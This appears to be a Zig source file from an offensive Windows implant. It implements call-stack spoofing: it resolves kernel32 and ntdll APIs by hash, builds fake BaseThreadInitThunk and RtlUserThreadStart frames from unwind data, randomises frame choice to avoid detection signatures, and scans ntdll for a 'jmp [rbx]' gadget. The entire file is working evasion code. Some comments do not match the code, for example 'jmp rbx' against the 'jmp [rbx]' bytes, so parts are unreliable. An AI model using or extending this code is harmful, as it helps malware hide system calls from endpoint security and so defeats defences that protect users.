const std = @import("std");
const common = @import("../common.zig");
const resolver = @import("../resolver.zig");
const defs = @import("../definitions/definitions.zig");
const UNWIND = @import("../definitions/UNWIND.zig");
const PE = @import("../definitions/PE.zig");
const hashes = @import("../definitions/HASHES.zig");
const dbg = common.dbg;

pub const FrameInfo = extern struct {
    return_address: usize,
    frame_size: usize,
};

pub const SpoofData = extern struct {
    fixup: usize = 0,               // +0x00: Address of the restoration label
    original_return_addr: usize = 0, // +0x08: Where to go after restoration
    rbx: usize = 0,                 // +0x10: Saved RBX
    rdi: usize = 0,                 // +0x18: Saved RDI
    frame_1_size: usize = 0,        // +0x20: BaseThreadInitThunk stack size
    frame_1_ret: usize = 0,         // +0x28: BaseThreadInitThunk return address
    gadget_size: usize = 0,         // +0x30: JMP RBX gadget frame size
    frame_0_size: usize = 0,        // +0x38: RtlUserThreadStart stack size
    frame_0_ret: usize = 0,         // +0x40: RtlUserThreadStart return address
    ssn: usize = 0,                 // +0x48: Syscall number
    gadget_ret: usize = 0,          // +0x50: JMP RBX gadget return address
    rsi: usize = 0,                 // +0x58: Saved RSI
    r12: usize = 0,                 // +0x60: Saved R12
    r13: usize = 0,                 // +0x68: Saved R13
    r14: usize = 0,                 // +0x70: Saved R14
    r15: usize = 0,                 // +0x78: Saved R15
    frame_2_size: usize = 0,        // +0x80: Unused/Extra frame size
    frame_2_ret: usize = 0,         // +0x88: Unused/Extra return address
};

/// Finds suitable frames and gadget to initialize SpoofData.
pub fn setupSyntheticStack(data: *SpoofData) !void {
    const k32 = hashes.H_KERNEL32;
    const ntdll = hashes.H_NTDLL;

    // 1. Resolve core entry point addresses
    const pBTIT = resolver.resolveAPI(k32, hashes.H_BASETHREADINITTHUNK) orelse return error.BTITNotFound;
    const pRUTS = resolver.resolveAPI(ntdll, hashes.H_RTLUSERTHREADSTART) orelse return error.RUTSNotFound;

    // 2. Find JMP RBX gadget in Kernel32 or Ntdll
    data.gadget_ret = findProxyGadget() orelse return error.GadgetNotFound;
    // Calculate gadget's frame size (it will be treated as the top frame)
    // We use a safe default or calculate from the module it's in
    const gadget_frame = findSuitableFrame(k32) orelse return error.FrameCalcError;
    data.gadget_size = gadget_frame.frame_size;

    // 3. Setup BaseThreadInitThunk frame (Frame 1)
    // In a real call stack, BTIT calls the user thread start. Offset 0x14 is common.
    data.frame_1_ret = @intFromPtr(pBTIT) + 0x14;
    const btit_info = findSuitableFrame(k32) orelse return error.FrameCalcError;
    data.frame_1_size = btit_info.frame_size;

    // 4. Setup RtlUserThreadStart frame (Frame 0)
    // Offset 0x21 is common for the call to BTIT.
    data.frame_0_ret = @intFromPtr(pRUTS) + 0x21;
    const ruts_info = findSuitableFrame(ntdll) orelse return error.FrameCalcError;
    data.frame_0_size = ruts_info.frame_size;
}

pub fn findSuitableFrame(dll_hash: u32) ?FrameInfo {
    const base_ptr = resolver.resolveModule(dll_hash) orelse return null;
    const base = @intFromPtr(base_ptr);
    const dos = @as(*const PE.IMAGE_DOS_HEADER, @ptrFromInt(base));
    const nt = @as(*const PE.IMAGE_NT_HEADERS64, @ptrFromInt(base + @as(usize, @intCast(dos.e_lfanew))));

    const exception_dir = nt.OptionalHeader.DataDirectory[3];
    if (exception_dir.VirtualAddress == 0) return null;

    const runtime_funcs = @as([*]const UNWIND.RUNTIME_FUNCTION, @ptrFromInt(base + exception_dir.VirtualAddress));
    const count = exception_dir.Size / @sizeOf(UNWIND.RUNTIME_FUNCTION);

    // Randomize start index to avoid static signature of fake stacks
    const system_time_ptr = @as(*const [2]u32, @ptrFromInt(0x7FFE0008));
    const start_idx = @as(usize, system_time_ptr[0]) % count;

    for (0..count) |i| {
        const idx = (start_idx + i) % count;
        const rf = runtime_funcs[idx];
        const ui_ptr = base + rf.UnwindData;
        const ui = @as(*const UNWIND.UNWIND_INFO, @ptrFromInt(ui_ptr));

        // Requirements for a good proxy frame:
        // 1. No Frame Register (simplifies construction)
        // 2. Reasonable size (e.g., 0x20 - 0x60)
        // 3. Not at the very beginning of a module
        if (ui.FrameRegOffset == 0 and ui.CountOfCodes > 0 and ui.CountOfCodes < 10) {
            var size: usize = 0;
            var valid = true;

            const unwind_codes = @as([*]const UNWIND.UNWIND_CODE, @ptrCast(&ui.UnwindCode));
            for (0..ui.CountOfCodes) |j| {
                const code = unwind_codes[j].Code;
                const op = code.UnwindOpAndOpInfo & 0xF;
                switch (op) {
                    UNWIND.UWOP_PUSH_NONVOL => size += 8,
                    UNWIND.UWOP_ALLOC_SMALL => {
                        const info = code.UnwindOpAndOpInfo >> 4;
                        size += (info * 8) + 8;
                    },
                    UNWIND.UWOP_ALLOC_LARGE => {
                        // We skip large allocations for simplicity in this PoC
                        valid = false;
                        break;
                    },
                    else => {},
                }
            }

            if (valid and size >= 0x20 and size <= 0x80) {
                return FrameInfo{
                    .return_address = base + rf.BeginAddress + ui.SizeOfProlog,
                    .frame_size = size + 8, // +8 for the return address slot
                };
            }
        }
    }

    return null;
}

/// Finds a 'jmp rbx' or 'call rbx' gadget in a signed DLL
pub fn findProxyGadget() ?usize {
    const ntdll = resolver.resolveModule(hashes.H_NTDLL) orelse return null;
    const base = @intFromPtr(ntdll);
    const dos = @as(*const PE.IMAGE_DOS_HEADER, @ptrFromInt(base));
    const nt = @as(*const PE.IMAGE_NT_HEADERS64, @ptrFromInt(base + @as(usize, @intCast(dos.e_lfanew))));

    const text_section = findSection(nt, ".text") orelse return null;
    const start = base + text_section.VirtualAddress;
    const end = start + text_section.Misc.VirtualSize;

    var ptr = start;
    while (ptr < end - 2) : (ptr += 1) {
        const b = @as([*]const u8, @ptrFromInt(ptr));
        // FF 23 = jmp [rbx]
        if (b[0] == 0xFF and b[1] == 0x23) {
            dbg("[StackSpoof] Found jmp [rbx] gadget at 0x{X}", .{ptr});
            return ptr;
        }
    }

    return null;
}

fn findSection(nt: *const PE.IMAGE_NT_HEADERS64, name: []const u8) ?PE.IMAGE_SECTION_HEADER {
    const section_ptr = @intFromPtr(nt) + @sizeOf(PE.IMAGE_NT_HEADERS64);
    const current = @as([*]const PE.IMAGE_SECTION_HEADER, @ptrFromInt(section_ptr));

    for (0..nt.FileHeader.NumberOfSections) |i| {
        const section = current[i];
        var sname: [8]u8 = undefined;
        @memcpy(&sname, &section.Name);
        if (std.mem.startsWith(u8, &sname, name)) return section;
    }
    return null;
}
